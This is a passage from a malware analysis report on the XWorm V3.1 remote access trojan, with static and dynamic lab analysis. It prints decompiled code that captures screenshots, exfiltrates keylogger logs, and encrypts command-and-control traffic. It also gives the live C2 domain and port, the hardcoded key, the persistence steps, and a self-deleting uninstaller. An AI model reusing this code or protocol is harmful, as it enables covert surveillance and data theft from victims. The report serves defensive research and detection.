public static extern bool capGetDriverDescriptionA(
    short wDriver,
    [MarshalAs(UnmanagedType.VBByRefStr)] ref string lpszName, int cbName,
    [MarshalAs(UnmanagedType.VBByRefStr)] ref string lpszVer,  int cbVer);
```

---

### Screenshot Capture (`$Cap` command)

```csharp
Rectangle bounds   = Screen.PrimaryScreen.Bounds;
Rectangle bounds2  = Screen.PrimaryScreen.Bounds;
Bitmap    bitmap   = new Bitmap(bounds2.Width, bounds.Height, PixelFormat.Format16bppRgb555);
Graphics  graphics = Graphics.FromImage(bitmap);
Size      size     = new Size(bitmap.Width, bitmap.Height);
graphics.CopyFromScreen(0, 0, 0, 0, size, CopyPixelOperation.SourceCopy);

MemoryStream memoryStream = new MemoryStream();
Bitmap   bitmap2   = new Bitmap(256, 156);
Graphics graphics2 = Graphics.FromImage(bitmap2);
// ... resize to 256×156 via DrawImage
bitmap2.Save(memoryStream, ImageFormat.Jpeg);

ClientSocket.Send(
    "#CAP" + SPL + Helper.ID() + SPL +
    Helper.BS(Helper.Compress(memoryStream.ToArray()))
);
```

- Captures the full primary screen at 16bpp
- Downsizes to 256×156 JPEG
- Compresses and Base64-encodes before sending back as `#CAP` response

---

### Keylogger Exfiltration (`OfflineGet` command)

```csharp
ClientSocket.Send(
    "OfflineGet" + SPL + Helper.ID() + SPL +
    File.ReadAllText(Settings.LoggerPath)
);
```

Reads the entire contents of `%TEMP%\Log.tmp` (populated by `XLogger`) and sends it to C2 in a single message. No chunking — the full log is transmitted at once.

---

## Helper Class — Utilities & Crypto Primitives

The `Helper` class (Token `0x0200000E`, `[StandardModule]`) is the shared utility layer used by every other class. It provides encoding helpers, AES encryption/decryption for live C2 traffic, GZip compression, the victim hardware ID, idle-time tracking, mutex management, sleep prevention, and the built-in User-Agent list.

---

### Fields

| Field | Type | Value / Purpose |
|---|---|---|
| `current` | `string` | `Process.GetCurrentProcess().MainModule.FileName` — full path of running executable |
| `Alphabet` | `const string` | `"abcdefghijklmnopqrstuvwxyz"` — source for random string generation |
| `Random` | `Random` | Shared `new Random()` instance |
| `Plugin` | `readonly string` | `"Software\\" + Helper.ID()` — per-victim plugin registry path |
| `userAgents` | `string[]` | Four hardcoded browser User-Agent strings (see below) |
| `Time` | `string` | Human-readable idle time string, updated by `LastAct()` loop |
| `sumoFidletime` | `TimeSpan` | Cumulative idle time accumulator |
| `fileStream` | `FileStream` | Open handle on the `.lnk` startup shortcut — keeps it locked |
| `_appMutex` | `Mutex` | Single-instance mutex handle |

**Hardcoded User-Agent pool** (used by the DDoS `TD()` function):

```
Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:66.0) Gecko/20100101 Firefox/66.0
Mozilla/5.0 (iPhone; CPU iPhone OS 11_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/11.0 Mobile/15E148 Safari/604.1
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.3112.113 Safari/537.36
```

---

### Encoding Helpers — SB() and BS()

```csharp
public static byte[] SB(string s)  { return Encoding.Default.GetBytes(s); }
public static string BS(byte[] b)  { return Encoding.Default.GetString(b); }
```

Both use `Encoding.Default` — the system's current ANSI code page — **not** UTF-8. This matters for the C2 AES key derivation: `Helper.SB(Settings.KEY)` passes ANSI-encoded bytes to MD5, so the effective key depends on the system locale of the victim machine.

---

### AES_Encryptor / AES_Decryptor — C2 Traffic Encryption

These are the live C2 encryption functions, distinct from `AlgorithmAES` (which is used only for config decryption). They use `Settings.KEY` (`<123456789>`) as the key source rather than the mutex.

```csharp
public static byte[] AES_Encryptor(byte[] input)
{
    RijndaelManaged rijndaelManaged       = new RijndaelManaged();
    MD5CryptoServiceProvider md5          = new MD5CryptoServiceProvider();
    rijndaelManaged.Key  = md5.ComputeHash(Helper.SB(Settings.KEY));  // MD5 of ANSI-encoded KEY → 16-byte key
    rijndaelManaged.Mode = CipherMode.ECB;
    ICryptoTransform cryptoTransform = rijndaelManaged.CreateEncryptor();
    array = cryptoTransform.TransformFinalBlock(input, 0, input.Length);
    return array;
}

public static byte[] AES_Decryptor(byte[] input)
{
    // identical setup, CreateDecryptor()
    rijndaelManaged.Key  = md5.ComputeHash(Helper.SB(Settings.KEY));
    rijndaelManaged.Mode = CipherMode.ECB;
    ICryptoTransform cryptoTransform = rijndaelManaged.CreateDecryptor();
    array = cryptoTransform.TransformFinalBlock(input, 0, input.Length);
    return array;
}
```

**Key difference from config encryption:**

| | Config (`AlgorithmAES`) | C2 Traffic (`Helper`) |
|---|---|---|
| Key source | `Settings.Mutex` → UTF-8 → MD5 → 32-byte overlap buffer | `Settings.KEY` → `Encoding.Default` (ANSI) → MD5 → 16-byte direct |
| Key size | 256-bit (AES-256) | 128-bit (AES-128, RijndaelManaged uses MD5 digest directly) |
| Mode | ECB | ECB |
| Used for | Decrypting stored config at startup | Encrypting/decrypting all live C2 messages |

---

### Compress() / Decompress() — GZip

```csharp
public static byte[] Compress(byte[] input)
{
    // BitConverter.GetBytes(input.Length) prepended as 4-byte little-endian length header
    // then GZipStream(MemoryStream, CompressionMode.Compress).Write(input, 0, input.Length)
    return array10;
}

public static byte[] Decompress(byte[] input)
{
    // Read 4-byte length header → BitConverter.ToInt32(array, 0)
    // GZipStream(MemoryStream(input), CompressionMode.Decompress).Read(...)
    return array11;
}
```

The format is: `[4-byte LE length header][GZip compressed data]`. Used for all binary payloads sent via `DW`, `FM`, `update`, and `plugin` commands.

---

### ID() — Hardware Fingerprint

```csharp
public static string ID()
{
    text = Helper.GetHashT(string.Concat(new object[]
    {
        Environment.ProcessorCount,
        Environment.UserName,
        Environment.MachineName,
        Environment.OSVersion,
        new DriveInfo(Path.GetPathRoot(Environment.SystemDirectory)).TotalSize
    }));
    // catch → "Err HWID"
    return text;
}
```

Generates a deterministic victim identifier by hashing five system properties. The same victim always produces the same ID across sessions, allowing the C2 operator to track and correlate the victim even after reconnects. `GetHashT()` is an MD5-based helper that returns a hex string.

---

### GetRandomString() — Temp File Name Generator

```csharp
public static string GetRandomString(int length)
{
    StringBuilder stringBuilder = new StringBuilder(length);
    for (int i = 0; i <= length - 1; i++)
        stringBuilder.Append("abcdefghijklmnopqrstuvwxyz"[Helper.Random.Next("abcdefghijklmnopqrstuvwxyz".Length)]);
    return stringBuilder.ToString();
}
```

Produces a lowercase alphabetic random string. Used to generate temp filenames for `RunDisk()` payloads and `Uninstaller` update drops, e.g. `%TEMP%\xkqmrz.exe`.

---

### PreventSleep() — Anti-Sleep / Anti-Screensaver

```csharp
public static void PreventSleep()
{
    Helper.SetThreadExecutionState((Helper.EXECUTION_STATE)2147483651U);
}
```

Calls `SetThreadExecutionState` (kernel32.dll) with the combined flags:

| Flag | Value | Meaning |
|---|---|---|
| `ES_CONTINUOUS` | `0x80000000` | Keep new state until next call |
| `ES_DISPLAY_REQUIRED` | `0x00000002` | Prevent display sleep |
| `ES_SYSTEM_REQUIRED` | `0x00000001` | Prevent system sleep |

Combined: `0x80000003` = `2147483651`. This keeps the victim machine awake indefinitely while the malware runs, ensuring the keylogger and C2 connection are never interrupted by sleep.

---

### LastAct() — Idle Time Tracker

```csharp
public static object LastAct()
{
    for (;;)
    {
        Thread.Sleep(1000);
        int lastInputTime = Helper.GetLastInputTime();
        if (Helper.LastLastIdletime > lastInputTime)
            Helper.sumoFidletime = Helper.sumoFidletime.Add(TimeSpan.FromSeconds((double)Helper.LastLastIdletime));
        else
            Helper.Time = Conversions.ToString(Helper.GetLastInputTime());
        Helper.LastLastIdletime = lastInputTime;
    }
}
```

Runs in a dedicated thread. Every second it reads the system idle time via `GetLastInputInfo` (user32.dll). The current idle seconds are stored in `Helper.Time` and sent to the C2 operator in every `PING!` heartbeat, giving the operator real-time visibility into whether the victim is actively at the keyboard.

---

### GetActiveWindowTitle()

```csharp
public static string GetActiveWindowTitle()
{
    StringBuilder stringBuilder = new StringBuilder(256);
    IntPtr foregroundWindow = Helper.GetForegroundWindow();
    if (Helper.GetWindowText(foregroundWindow, stringBuilder, 256) > 0)
        return stringBuilder.ToString();
    return "";
}
```

P/Invoke `GetForegroundWindow` + `GetWindowText` (user32.dll). Returns the title bar text of the currently focused window. Sent with every `PING!` heartbeat so the operator can see what the victim is actively doing.

---

### CreateMutex() / CloseMutex()

```csharp
public static bool CreateMutex()
{
    bool flag;
    Helper._appMutex = new Mutex(false, Settings.Mutex, out flag);
    return flag;
}

public static void CloseMutex()
{
    if (Helper._appMutex != null)
    {
        Helper._appMutex.Close();
        Helper._appMutex = null;
    }
}
```

`CreateMutex()` returns `true` only if the mutex was newly created (no existing instance). Called at startup — if it returns `false`, the process exits. `CloseMutex()` releases the handle and is called by the `rec` command before restarting.

---

## ClientSocket Class — C2 Protocol Layer

The `ClientSocket` class (Token `0x02000009`) manages the full TCP connection lifecycle, implements the length-prefixed framing protocol, and builds the registration beacon.

---

### Protocol Wire Format

Every message on the wire follows this exact structure:

```
[ ASCII length string ][ 0x00 null byte ][ AES-128-ECB ciphertext ]
```

**Send path:**
```csharp
byte[] array  = Helper.AES_Encryptor(Helper.SB(msg));          // encrypt plaintext
byte[] array2 = Helper.SB(array.Length.ToString() + "\0");     // length + null terminator
// write array2 then array into MemoryStream → BeginSend
```

**Receive path:**
- Reads one byte at a time until `0x00` is received — accumulates the ASCII length string
- Parses the length, allocates exact-size buffer
- Reads until `buffer.Length == BufferLength`
- Dispatches complete payload to `ThreadPool` → `Messages.Read()`

This framing means Wireshark will show: `"80\x00"` followed by 80 bytes of AES ciphertext, for a message whose ciphertext is 80 bytes long.

---

### Registration Beacon — Info()

Sent immediately on connection before any commands are processed:

```csharp
"INFO" + SPL + Helper.ID()
       + SPL + Environment.UserName
       + SPL + OSFullName + ServicePack + " " + (32bit|64bit)
       + SPL + "XWorm V3.1"
       + SPL + INDATE()
       + SPL + Spread()
       + SPL + UAC()
       + SPL + Messages.Cam()
       + SPL + Antivirus()
```

**Field breakdown:**

| Field | Source | Example |
|---|---|---|
| Command | hardcoded | `INFO` |
| HWID | `Helper.ID()` | MD5 hash of hardware properties |
| Username | `Environment.UserName` | `flare` |
| OS | `ComputerInfo.OSFullName` + SP + bitness | ` Windows 10 Pro  64bit` |
| Version | hardcoded | `XWorm V3.1` |
| Install date | `FileInfo(current).LastWriteTime` | `19/03/2026` |
| Spread | filename == `USB.exe` ? | `False` |
| UAC | `WindowsPrincipal.IsInRole(Administrator)` | `False` |
| Webcam | `Messages.Cam()` | `True` / `False` |
| Antivirus | WMI `SecurityCenter2\AntivirusProduct` | `Windows Defender,` |

This confirms the exact malware version string embedded in the binary: **`XWorm V3.1`**.

---

### Heartbeat — Ping()

Sent on a randomised timer of 10–15 seconds:

```csharp
ClientSocket.Send("PING!" + Settings.SPL + Helper.GetActiveWindowTitle() + Settings.SPL + Helper.Time);
```

Every heartbeat tells the operator: the victim is alive, what window they have focused, and how many seconds they have been idle. The timer interval is `new Random().Next(10000, 15000)` — randomised to avoid fixed-interval detection.

---

### Antivirus Detection

```csharp
ManagementObjectSearcher searcher = new ManagementObjectSearcher(
    "\\\\" + Environment.MachineName + "\\root\\SecurityCenter2",
    "Select * from AntivirusProduct");
// appends each managementBaseObject["displayName"] + ","
```

WMI query against `root\SecurityCenter2\AntivirusProduct`. Returns a comma-separated list of installed AV product display names, or `"None"` if empty or on error. Included in the `INFO` beacon.

---

## Uninstaller Class — Self-Removal & Update

`Uninstaller.UNS(bool IsUpdate, string Str, byte[] B)` (Token `0x06000039`) handles both clean uninstall and in-place binary update. It removes all three persistence artifacts, then self-deletes via a temporary batch file.

```csharp
public static void UNS(bool IsUpdate, string Str, byte[] B)
{
    // 1. If updating: write new binary to %TEMP%\<random6><Str>
    if (IsUpdate)
        File.WriteAllBytes(Path.Combine(Path.GetTempPath(), Helper.GetRandomString(6) + Str), B);

    // 2. Delete AppData persistence copy
    File.Delete(Settings.InstallDir + "\\" + Path.GetFileName(Helper.current));

    // 3. Delete Run registry value
    Registry.CurrentUser
        .OpenSubKey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true)
        .DeleteValue(Path.GetFileNameWithoutExtension(Helper.current), false);

    // 4. Close fileStream lock on .lnk, then delete it
    string lnk = Environment.GetFolderPath(Environment.SpecialFolder.Startup)
               + "\\" + Path.GetFileNameWithoutExtension(Helper.current) + ".lnk";
    if (File.Exists(lnk)) { Helper.fileStream.Close(); File.Delete(lnk); }

    // 5. Write self-deleting batch script to %TEMP%
    string bat = Path.GetTempFileName() + ".bat";
    // @echo off
    // timeout 3 > NUL
    // CD <StartupPath>
    // DEL "<exe>" /f /q
    // CD %TEMP%
    // DEL "<bat>" /f /q

    // 6. If updating: launch new binary first
    if (IsUpdate) Process.Start(Str);

    // 7. Launch bat hidden, then Environment.Exit(0)
    Process.Start(new ProcessStartInfo { FileName = bat, CreateNoWindow = true,
        WindowStyle = ProcessWindowStyle.Hidden, UseShellExecute = false });
    Environment.Exit(0);
}
```

**Removal sequence:**

| Step | Action | Target |
|---|---|---|
| 1 | Drop new binary (update only) | `%TEMP%\<random6><ext>` |
| 2 | Delete persistence copy | `%AppData%\<malware>.exe` |
| 3 | Delete Run key value | `HKCU\...\CurrentVersion\Run\<name>` |
| 4 | Release `.lnk` file lock, delete shortcut | `%APPDATA%\...\Startup\<name>.lnk` |
| 5 | Write delayed self-delete `.bat` | `%TEMP%\<random>.bat` |
| 6 | Launch new binary (update only) | — |
| 7 | Launch `.bat` hidden, exit process | Deletes original exe after 3-second delay |

The 3-second `timeout` in the batch script gives the process time to fully exit before the `DEL` command runs. The batch file also deletes itself as the final line. After a clean uninstall, no executable, registry value, or startup shortcut remains.

**The `.lnk` lock detail** — `Helper.fileStream` is the open `FileStream` on the startup shortcut created during installation. The Uninstaller explicitly calls `Helper.fileStream.Close()` before attempting to delete it, because without releasing this handle the `File.Delete()` call would throw an access-denied exception.

---

## Dynamic Analysis

**Date:** 19/03/2026 — 21:38 UTC+1  
**Environment:** FlareVM — VirtualBox Host-Only network, FakeNet-NG v3.5, ProcMon, Regshot, Wireshark  
**Sample:** `xworm.exe` executed from `C:\Users\flare\Desktop\`

---

### Network Behavior — FakeNet-NG

**DNS resolution (09:38:46 PM):**

`xworm.exe` (PID 5632) issued both an A and AAAA DNS query for `jerrymac2008.duckdns.org` — exactly the decrypted `Host` value from static analysis. FakeNet redirected both queries to its local listener at `10.0.5.15`.

```
xworm.exe (5632) requested UDP 10.0.5.15:53
DNS Server: Received A    request for domain 'jerrymac2008.duckdns.org'
DNS Server: Received AAAA request for domain 'jerrymac2008.duckdns.org'
```

**TCP connection (09:38:46 PM):**

Immediately after DNS resolution, `xworm.exe` connected on TCP port 4078. FakeNet's `RawTCPListener` accepted the connection and logged the raw payload:

```
xworm.exe (5632) requested TCP 192.0.2.123:4078
RawTCPListener: 196 bytes received
```

The connection timed out after 10 seconds (`Connection timeout` at 09:38:56 PM) because FakeNet's `RawListener` does not respond — the malware received no server reply and the reconnect jitter loop (3–10 seconds) fired again at 09:42:33 PM with an identical beacon.

---

### C2 Registration Beacon — Decrypted

**Wire format observed:**

```
[ "192" ][ 0x00 ][ 192 bytes AES-128-ECB ciphertext ]
```

The ASCII length prefix `192` followed by a null byte, then 192 bytes of ciphertext — exactly matching the `ClientSocket.Send()` framing documented in static analysis.

**Decryption** (AES-128-ECB, key = `MD5("<123456789>")` = `dadefdfd3df5ba731438e7569f826962`):

```
INFO<Xwormmm>9ECAF35B7A5D26FAB5DC<Xwormmm>flare<Xwormmm> Windows 10 Pro 64bit<Xwormmm>XWorm V3.1<Xwormmm>19/03/2026<Xwormmm>False<Xwormmm>False<Xwormmm>False<Xwormmm>Windows Defender
```

**Field breakdown:**

| Field | Value | Notes |
|---|---|---|
| Command | `INFO` | Registration beacon |
| HWID | `9ECAF35B7A5D26FAB5DC` | MD5 hash of victim hardware properties |
| Username | `flare` | `Environment.UserName` |
| OS | `Windows 10 Pro 64bit` | `ComputerInfo.OSFullName` + bitness |
| Version | `XWorm V3.1` | Hardcoded malware version string — confirms exact build |
| Install date | `19/03/2026` | `FileInfo(xworm.exe).LastWriteTime` |
| Spread | `False` | Filename is not `USB.exe` |
| Admin / UAC | `False` | Not running as administrator |
| Webcam | `False` | No webcam driver found via `capGetDriverDescriptionA` |
| Antivirus | `Windows Defender` | WMI `SecurityCenter2\AntivirusProduct` query result |

---

### Persistence — Regshot Diff

Three persistence artifacts confirmed by Regshot diff:

**1. Registry Run key:**
```
HKU\...\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\xworm
Value: "C:\Users\flare\AppData\Roaming\xworm.exe"
```

**2. AppData binary drop:**
```
C:\Users\flare\AppData\Roaming\xworm.exe  (new file)
```

**3. Startup folder shortcut:**
```
C:\Users\flare\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\xworm.lnk  (new file)
```

All three match exactly what was predicted from static analysis of `Main()` and `Uninstaller`.

**Additional Regshot observation:**

The AppCompatFlags entry confirms execution from the original desktop path:
```
HKU\...\AppCompatFlags\Compatibility Assistant\Store\C:\Users\flare\Desktop\xworm.exe
```

---

### Keylogger Output — Log.tmp

`C:\Users\flare\AppData\Local\Temp\Log.tmp` was created immediately after execution. The file captured all keystrokes and active window titles during the session:

```
### Capturing from Ethernet 3 ###
[WIN]

### SearchApp ###
note[ENTER]

### Untitled - Notepad ###
e

### *Untitled - Notepad ###
azgzekjfizjgbzeoigneaongoeeigueujngberoivn[ENTER]afnzigvonzrgzonvzroignzregf=zvnzvcàçhn"égovsnrvnosenf[CAPSLOCK:ON]N[Shift]&?EZOFN1316[Shift]D16A8ZGFARFHBZRGZEGEV[CAPSLOCK:OFF]bsrgzeberhzevsbntenjethgzef[ENTER]zegnzijgbnzriceaazebeazfngfzikgb[ENTER]anaefgihbzaondagona[ENTER]fnaigng[ENTER]agnogngpogpnbrfl,gbpon,eazpongaepnbapizjr[SPACE]bfpijfbpjiaefaeaghegffeaggeageag

### explorer ###
[WIN][WIN][WIN][WIN][WIN][WIN][WIN][WIN][WIN]r[Shift][Shift]%temp[Shift]%[ENTER]
```

**Observations:**

- Window titles are wrapped in `### title ###` markers — every focus change is logged
- All keystrokes are recorded including special keys: `[WIN]`, `[ENTER]`, `[Shift]`, `[CAPSLOCK:ON/OFF]`, `[SPACE]`
- The final `explorer` session shows the analyst navigating to `%temp%` via Win+R — the keylogger captured this navigation attempt in real time
- The keylogger began writing to `Log.tmp` within seconds of execution, before any C2 contact was established

---

### Confirmed vs. Static Analysis Predictions

| Finding | Predicted (Static) | Observed (Dynamic) | Match |
|---|---|---|---|
| DNS query for `jerrymac2008.duckdns.org` | ✓ | ✓ | ✅ |
| TCP connection to port 4078 | ✓ | ✓ | ✅ |
| Wire format: ASCII length + `\x00` + AES ciphertext | ✓ | ✓ | ✅ |
| AES-128-ECB, key = MD5(`<123456789>`) | ✓ | ✓ | ✅ |
| INFO beacon with 10 fields split on `<Xwormmm>` | ✓ | ✓ | ✅ |
| Malware version `XWorm V3.1` | ✓ | ✓ | ✅ |
| Run key `HKCU\...\Run\xworm` | ✓ | ✓ | ✅ |
| Binary drop `%AppData%\xworm.exe` | ✓ | ✓ | ✅ |
| Startup shortcut `xworm.lnk` | ✓ | ✓ | ✅ |
| Keylogger `%TEMP%\Log.tmp` created on startup | ✓ | ✓ | ✅ |
| Reconnect jitter loop fires after timeout | ✓ | ✓ | ✅ |

---

## External References

Further reading on the XWorm family from other researchers and threat intelligence platforms:

| Source | Link |
|---|---|
| ANY.RUN — XWorm malware overview & sandbox runs | https://any.run/malware-trends/xworm/ |
| Malpedia — XWorm family page | https://malpedia.caad.fkie.fraunhofer.de/details/win.xworm |
| Point Wild — XWorm Malware Analysis Report | https://www.pointwild.com/threat-intelligence/xworm-malware-analysis-report |
| Trellix — XWorm v6 plugins deep-dive | https://www.trellix.com/blogs/research/xworm-v6-exploring-pivotal-plugins/ |
| Trellix — XWorm as MaaS, 2025 surge analysis | https://www.trellix.com/blogs/research/malware-as-a-service-redefined-xworm-rat/ |
| Picus Security — XWorm v6 resurrection analysis | https://www.picussecurity.com/resource/blog/xworm-rises-again-dissecting-the-modular-malwares-v6-resurrection |
| Cybanetix — XWorm RAT technical analysis report (PDF) | https://cybanetix.com/wp-content/uploads/2025/11/XWORM-Malware-Analysis-Report-1.pdf |
| Recorded Future — H1 2025 malware trends (XWorm in top RATs) | https://www.recordedfuture.com/research/h1-2025-malware-and-vulnerability-trends |
